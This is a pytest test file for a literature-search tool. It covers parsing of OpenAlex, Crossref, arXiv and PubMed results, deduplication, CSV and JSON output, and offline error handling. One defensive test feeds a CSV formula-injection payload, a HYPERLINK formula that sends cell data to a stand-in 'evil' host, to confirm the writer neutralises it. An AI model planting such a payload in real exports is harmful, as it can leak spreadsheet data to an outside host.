"""文献检索脚本测试：解析、去重、合并、输出与网络失败记录（全部离线）。"""

from __future__ import annotations

import csv
import importlib.util
import json
from pathlib import Path

import pytest

SCRIPTS = Path(__file__).resolve().parents[1] / "core" / "skills" / "literature-review" / "scripts"


def _load(name: str):
    spec = importlib.util.spec_from_file_location(name, SCRIPTS / f"{name}.py")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


search_mod = _load("literature_search")

OPENALEX = {
    "results": [
        {
            "title": "Deep <i>Learning</i> for Surveys",
            "publication_year": 2020,
            "doi": "https://doi.org/10.1000/ABC",
            "id": "https://openalex.org/W1",
            "primary_location": {"source": {"display_name": "Journal of Tests"}},
            "authorships": [
                {"author": {"display_name": "Alice Zhang"}},
                {"author": {"display_name": "Bob Li"}},
            ],
            "abstract_inverted_index": {"This": [0], "is": [1], "an": [2], "abstract": [3]},
        }
    ]
}

CROSSREF = {
    "message": {
        "items": [
            {
                "title": ["A Crossref Paper"],
                "author": [{"given": "Carol", "family": "Wang"}, {"name": "Research Group"}],
                "issued": {"date-parts": [[2019, 5]]},
                "container-title": ["Proceedings of Tests"],
                "DOI": "10.2000/XYZ",
                "URL": "https://doi.org/10.2000/xyz",
                "abstract": "<jats:p>Crossref abstract with &amp; entity.</jats:p>",
            }
        ]
    }
}

SEMANTIC = {
    "data": [
        {
            "title": "Semantic Paper",
            "authors": [{"name": "Dan"}, {"name": "Eve"}],
            "year": 2021,
            "externalIds": {"DOI": "10.3000/S2"},
            "venue": "S2 Venue",
            "abstract": "S2 abstract",
            "url": "https://example.org/s2",
        }
    ]
}

ARXIV_XML = """<?xml version="1.0" encoding="UTF-8"?>
<feed xmlns="http://www.w3.org/2005/Atom" xmlns:arxiv="http://arxiv.org/schemas/atom">
  <entry>
    <id>http://arxiv.org/abs/2101.00001v1</id>
    <title>An arXiv Paper</title>
    <summary>Arxiv abstract.</summary>
    <published>2021-01-01T00:00:00Z</published>
    <author><name>Frank</name></author>
    <arxiv:doi>10.4000/ArXiv</arxiv:doi>
    <arxiv:journal_ref>Journal of arXiv</arxiv:journal_ref>
  </entry>
</feed>
"""

PUBMED_ESEARCH = {"esearchresult": {"idlist": ["111", "222"]}}
PUBMED_ESUMMARY = {
    "result": {
        "uids": ["111", "222"],
        "111": {
            "title": "PubMed One",
            "pubdate": "2018 Mar",
            "source": "J Test",
            "fulljournalname": "Journal of Tests",
            "authors": [{"name": "Grace"}],
            "articleids": [{"idtype": "doi", "value": "10.5000/PM1"}],
        },
        "222": {
            "title": "PubMed Two",
            "pubdate": "2022",
            "source": "Another Journal",
            "authors": [{"name": "Heidi"}],
            "articleids": [],
        },
    }
}


def _rec(**overrides):
    record = {
        "title": "Title",
        "authors": ["Author"],
        "year": 2020,
        "doi": "",
        "venue": "Venue",
        "abstract": "",
        "url": "",
        "source": "test",
    }
    record.update(overrides)
    return record


class TestParsers:
    def test_openalex_record_and_inverted_abstract(self):
        records = search_mod.parse_openalex(OPENALEX)
        assert len(records) == 1
        record = records[0]
        assert record["title"] == "Deep Learning for Surveys"
        assert record["authors"] == ["Alice Zhang", "Bob Li"]
        assert record["year"] == 2020
        assert record["doi"] == "10.1000/abc"
        assert record["venue"] == "Journal of Tests"
        assert record["abstract"] == "This is an abstract"
        assert record["url"] == "https://doi.org/10.1000/ABC"
        assert record["source"] == "openalex"

    def test_crossref_record_cleans_markup(self):
        records = search_mod.parse_crossref(CROSSREF)
        assert len(records) == 1
        record = records[0]
        assert record["title"] == "A Crossref Paper"
        assert record["authors"] == ["Carol Wang", "Research Group"]
        assert record["year"] == 2019
        assert record["doi"] == "10.2000/xyz"
        assert record["venue"] == "Proceedings of Tests"
        assert record["abstract"] == "Crossref abstract with & entity."

    def test_semantic_scholar_record(self):
        records = search_mod.parse_semantic_scholar(SEMANTIC)
        assert records[0]["authors"] == ["Dan", "Eve"]
        assert records[0]["doi"] == "10.3000/s2"
        assert records[0]["url"] == "https://example.org/s2"

    def test_arxiv_atom_record(self):
        records = search_mod.parse_arxiv(ARXIV_XML)
        assert len(records) == 1
        record = records[0]
        assert record["title"] == "An arXiv Paper"
        assert record["authors"] == ["Frank"]
        assert record["year"] == 2021
        assert record["doi"] == "10.4000/arxiv"
        assert record["venue"] == "Journal of arXiv"
        assert record["abstract"] == "Arxiv abstract."
        assert record["url"].endswith("2101.00001v1")

    def test_pubmed_records(self):
        records = search_mod.parse_pubmed(PUBMED_ESEARCH, PUBMED_ESUMMARY)
        assert len(records) == 2
        assert records[0]["doi"] == "10.5000/pm1"
        assert records[0]["year"] == 2018
        assert records[0]["url"] == "https://pubmed.ncbi.nlm.nih.gov/111/"
        assert records[1]["doi"] == ""
        assert records[1]["venue"] == "Another Journal"

    def test_clean_text_preserves_math_comparison(self):
        assert search_mod._clean_text("p < 0.05 > baseline") == "p < 0.05 > baseline"
        assert search_mod._clean_text("CO<sub>2</sub>") == "CO 2"


class TestDedupe:
    def test_same_doi_different_case_and_prefix_merges(self):
        records = [
            _rec(title="Paper A", authors=["A"], doi="10.1000/ABC", source="openalex"),
            _rec(
                title="Paper A (preprint)",
                authors=["A", "B"],
                doi="https://doi.org/10.1000/abc",
                venue="Other Venue",
                abstract="Long abstract",
                source="crossref",
            ),
        ]
        merged = search_mod.dedupe_records(records)
        assert len(merged) == 1
        assert merged[0]["doi"] == "10.1000/abc"
        assert merged[0]["authors"] == ["A", "B"]
        assert merged[0]["source"] == "openalex;crossref"
        assert merged[0]["abstract"] == "Long abstract"

    def test_same_normalized_title_without_doi_merges(self):
        records = [
            _rec(title="A Study: Of Things!", doi="", source="openalex"),
            _rec(title="a study of things", doi="", year=2021, source="arxiv"),
        ]
        merged = search_mod.dedupe_records(records)
        assert len(merged) == 1
        assert merged[0]["year"] == 2020  # 先出现的元数据优先
        assert merged[0]["source"] == "openalex;arxiv"

    def test_title_match_upgrades_missing_doi(self):
        records = [
            _rec(title="Same Title", doi="", source="arxiv"),
            _rec(title="same-title", doi="10.1000/LATE", source="crossref"),
        ]
        merged = search_mod.dedupe_records(records)
        assert len(merged) == 1
        assert merged[0]["doi"] == "10.1000/late"

    def test_different_dois_same_title_stay_separate(self):
        records = [
            _rec(title="Same Title", doi="10.1000/a"),
            _rec(title="Same Title", doi="10.1000/b"),
        ]
        assert len(search_mod.dedupe_records(records)) == 2

    def test_ambiguous_title_with_no_doi_copy_stays_separate(self):
        """同标题已有多个不同 DOI 时，无 DOI 副本不随意归并。"""
        records = [
            _rec(title="Same Title", doi="10.1000/a"),
            _rec(title="Same Title", doi="10.1000/b"),
            _rec(title="Same Title", doi=""),
        ]
        assert len(search_mod.dedupe_records(records)) == 3

    def test_empty_records_are_dropped(self):
        records = [
            _rec(title="", doi=""),
            _rec(title="Real Title", doi="10.1000/x"),
        ]
        merged = search_mod.dedupe_records(records)
        assert len(merged) == 1
        assert merged[0]["title"] == "Real Title"


class TestOutput:
    def test_write_csv_fixed_columns_and_utf8_sig(self, tmp_path):
        path = tmp_path / "out" / "records.csv"
        search_mod.write_csv(path, [_rec(title="中文标题", authors=["张三", "李四"], abstract="第一行\n第二行")])
        text = path.read_text(encoding="utf-8-sig")
        header = text.splitlines()[0]
        assert header.split(",") == list(search_mod.CSV_COLUMNS)
        rows = list(csv.DictReader(text.splitlines()))
        assert rows[0]["title"] == "中文标题"
        assert rows[0]["authors"] == "张三; 李四"
        assert rows[0]["abstract"] == "第一行 第二行"
        assert path.read_bytes().startswith(b"\xef\xbb\xbf")

    def test_csv_formula_injection_neutralized(self, tmp_path):
        path = tmp_path / "out" / "records.csv"
        search_mod.write_csv(path, [_rec(
            title='=HYPERLINK("http://evil/?x="&A1,"click")',
            authors=["+cmd"],
            abstract="@formula",
        )])
        rows = list(csv.DictReader(path.read_text(encoding="utf-8-sig").splitlines()))
        assert rows[0]["title"].startswith("'=")
        assert rows[0]["authors"].startswith("'+")
        assert rows[0]["abstract"].startswith("'@")

    def test_write_json_keeps_chinese(self, tmp_path):
        path = tmp_path / "out" / "records.json"
        payload = search_mod.build_payload(["检索"], ["openalex"], [_rec(title="中文")], [])
        search_mod.write_json(path, payload)
        loaded = json.loads(path.read_text(encoding="utf-8"))
        assert loaded["count"] == 1
        assert loaded["records"][0]["title"] == "中文"
        assert loaded["errors"] == []


class TestSearch:
    def test_network_failure_is_reported_not_swallowed(self, monkeypatch):
        def boom(url, timeout, headers):
            raise OSError("network down")

        monkeypatch.setattr(search_mod, "_http_get", boom)
        records, errors = search_mod.search(["q"], ["openalex", "crossref"])
        assert records == []
        assert [error["source"] for error in errors] == ["openalex", "crossref"]
        assert all("network down" in error["error"] for error in errors)

    def test_partial_failure_keeps_successful_source(self, monkeypatch):
        def fake_get(url, timeout, headers):
            if "openalex" in url:
                return json.dumps(OPENALEX).encode("utf-8")
            raise OSError("crossref down")

        monkeypatch.setattr(search_mod, "_http_get", fake_get)
        records, errors = search_mod.search(["q"], ["openalex", "crossref"])
        assert len(records) == 1
        assert records[0]["doi"] == "10.1000/abc"
        assert errors[0]["source"] == "crossref"

    def test_offline_fixture_never_calls_network(self, monkeypatch):
        def boom(url, timeout, headers):
            raise AssertionError("offline 模式不应联网")

        monkeypatch.setattr(search_mod, "_http_get", boom)
        fixture = {"openalex": OPENALEX, "crossref": CROSSREF, "arxiv": ARXIV_XML}
        records, errors = search_mod.search(["q"], ["openalex", "crossref", "arxiv"], fixture=fixture)
        assert errors == []
        assert len(records) == 3

    def test_offline_fixture_missing_source_is_error(self):
        records, errors = search_mod.search(["q"], ["pubmed"], fixture={"openalex": OPENALEX})
        assert records == []
        assert "fixture" in errors[0]["error"]

    def test_multi_source_merge_in_search(self, monkeypatch):
        shared = dict(OPENALEX)
        shared["results"] = [dict(OPENALEX["results"][0], doi="10.2000/xyz")]
        monkeypatch.setattr(
            search_mod, "_http_get",
            lambda url, timeout, headers: json.dumps(shared).encode("utf-8"),
        )
        fixture = {"openalex": shared, "crossref": CROSSREF}
        records, errors = search_mod.search(["q"], ["openalex", "crossref"], fixture=fixture)
        assert errors == []
        assert len(records) == 1
        assert records[0]["source"] == "openalex;crossref"
        assert records[0]["venue"] == "Journal of Tests"  # 先出现的非空 venue 优先


class TestVerify:
    def test_doi_title_match_is_verified(self, monkeypatch):
        monkeypatch.setattr(
            search_mod, "_http_get",
            lambda url, timeout, headers: json.dumps(
                {"message": {"title": ["Deep Learning for Surveys"]}}
            ).encode("utf-8"),
        )
        record = _rec(title="Deep learning for surveys", doi="https://doi.org/10.1000/ABC")
        assert search_mod.verify_record(record, 1, "") == "verified"

    def test_doi_title_conflict_is_mismatch(self, monkeypatch):
        monkeypatch.setattr(
            search_mod, "_http_get",
            lambda url, timeout, headers: json.dumps(
                {"message": {"title": ["A Completely Different Paper"]}}
            ).encode("utf-8"),
        )
        record = _rec(title="Deep learning for surveys", doi="10.1000/abc")
        assert search_mod.verify_record(record, 1, "") == "mismatch"

    def test_no_doi_or_network_error_is_unverified(self, monkeypatch):
        record = _rec(title="No DOI", doi="")
        assert search_mod.verify_record(record, 1, "") == "unverified"

        def boom(url, timeout, headers):
            raise OSError("network down")

        monkeypatch.setattr(search_mod, "_http_get", boom)
        record = _rec(title="DOI", doi="10.1000/abc")
        assert search_mod.verify_record(record, 1, "") == "unverified"

    def test_verify_limit_marks_rest_unverified(self, monkeypatch):
        monkeypatch.setattr(
            search_mod, "_http_get",
            lambda url, timeout, headers: json.dumps(
                {"message": {"title": ["Same Title"]}}
            ).encode("utf-8"),
        )
        records = [_rec(title="Same Title", doi="10.1000/a"),
                   _rec(title="Same Title", doi="10.1000/b")]
        summary = search_mod.verify_records(records, limit=1, timeout=1, mailto="")
        assert records[0]["verification"] == "verified"
        assert records[1]["verification"] == "unverified"
        assert summary["verified"] == 1
        assert summary["unverified"] == 1


class TestCli:
    def test_offline_cli_writes_json_and_csv(self, tmp_path):
        fixture_path = tmp_path / "fixture.json"
        fixture_path.write_text(
            json.dumps({"sources": {"openalex": OPENALEX, "crossref": CROSSREF}}),
            encoding="utf-8",
        )
        out_json = tmp_path / "review" / "search.json"
        out_csv = tmp_path / "review" / "search.csv"
        code = search_mod.main([
            "--query", "测试", "--query", "survey",
            "--sources", "openalex,crossref",
            "--offline", str(fixture_path),
            "--out-json", str(out_json),
            "--out-csv", str(out_csv),
        ])
        assert code == 0
        payload = json.loads(out_json.read_text(encoding="utf-8"))
        assert payload["count"] == 2
        assert payload["queries"] == ["测试", "survey"]
        assert payload["errors"] == []
        rows = list(csv.DictReader(out_csv.read_text(encoding="utf-8-sig").splitlines()))
        assert len(rows) == 2

    def test_cli_rejects_unknown_source(self):
        with pytest.raises(SystemExit) as exc:
            search_mod.main(["--query", "q", "--sources", "cnki"])
        assert exc.value.code == 2

    def test_cli_rejects_bad_fixture(self, tmp_path):
        fixture = tmp_path / "bad.json"
        fixture.write_text("{not json", encoding="utf-8")
        with pytest.raises(SystemExit) as exc:
            search_mod.main(["--query", "q", "--offline", str(fixture)])
        assert exc.value.code == 2